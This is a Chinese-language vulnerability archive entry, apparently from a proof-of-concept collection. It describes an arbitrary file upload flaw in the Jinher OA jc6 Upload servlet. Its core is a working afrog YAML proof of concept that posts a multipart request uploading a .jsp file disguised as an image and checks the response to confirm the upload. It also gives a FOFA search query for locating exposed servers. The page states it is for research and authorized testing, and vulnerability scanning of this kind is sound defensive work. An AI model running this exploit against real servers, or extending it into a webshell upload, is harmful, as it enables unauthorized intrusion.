---
title: 'jinher-jc6-servlet-upload-fileupload: 金和OA jc6/servlet/Upload接口存在任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA jc6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-jc6-servlet-upload-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/GhCsHWBDkXHYaRftktS6if12QKUlsL2f7Hn-OxywLRqZIoMmpgpZZtRfS_Y1eQgZs39JOZFaykKcsoO7a1eV_-xZY-A0r-z5SkJpOARP-Nbv7rSknhZSdVXol4Uamz-Q5xotEPEzXthxrYc8NiCWkNJeiA
references:
- https://blog.csdn.net/jjjj1029056414/article/details/135614651
- https://cn-sec.com/archives/2397548.html
- https://cn-sec.com/archives/3028810.html
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_jc6_ntko-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135480731
- https://cn-sec.com/archives/2426826.html
- https://blog.csdn.net/weixin_43167326/article/details/135713740
- https://blog.csdn.net/fushuang333/article/details/135659309
- https://cn-sec.com/archives/2469765.html
---

# jinher-jc6-servlet-upload-fileupload: 金和OA jc6/servlet/Upload接口存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GhCsHWBDkXHYaRftktS6if12QKUlsL2f7Hn-OxywLRqZIoMmpgpZZtRfS_Y1eQgZs39JOZFaykKcsoO7a1eV_-xZY-A0r-z5SkJpOARP-Nbv7rSknhZSdVXol4Uamz-Q5xotEPEzXthxrYc8NiCWkNJeiA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA jc6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和OA jc6/servlet/Upload接口存在任意文件上传漏洞。fofa: app="金和网络-金和OA"||body="/jc6/platform/sys/login"

## PoC

```yaml
id: jinher-jc6-servlet-upload-fileupload

info:
  name: 金和OA jc6/servlet/Upload接口存在任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    金和OA jc6/servlet/Upload接口存在任意文件上传漏洞。
    fofa: app="金和网络-金和OA"||body="/jc6/platform/sys/login"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzIxMjEzMDkyMA==&mid=2247485062&idx=1&sn=e28ca583776a495211c17c3ca4b4fbaa
  tags: jinher,jc6,fileupload
  created: 2024/01/16

set:
  rboundary: randomLowercase(8)
  filename: randomLowercase(6)
  bodystr: randomLowercase(16)
rules:
  r0:
    request:
      method: POST
      path: /jc6/servlet/Upload?officeSaveFlag=0&dbimg=false&path=&setpath=/upload/
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"img\"; filename=\"{{filename}}.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{bodystr}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'arr[0]=parent.pubFileName') &&
      response.body.bcontains(b'arr[1]=parent.pubBz') &&
      response.body.bcontains(b"arr[2]='/upload/")
expression: r0()
```

独立文件：[`pocs/2025/2025_jinher-jc6-servlet-upload-fileupload-金和oa-jc6-servlet-upload接口存在任意文件上传漏洞.yaml`](../../pocs/2025/2025_jinher-jc6-servlet-upload-fileupload-金和oa-jc6-servlet-upload接口存在任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-jc6-servlet-upload-fileupload.yaml
- https://blog.csdn.net/jjjj1029056414/article/details/135614651
- https://cn-sec.com/archives/2397548.html
- https://cn-sec.com/archives/3028810.html
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_jc6_ntko-upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135480731
- https://cn-sec.com/archives/2426826.html
- https://blog.csdn.net/weixin_43167326/article/details/135713740
- https://blog.csdn.net/fushuang333/article/details/135659309
- https://cn-sec.com/archives/2469765.html
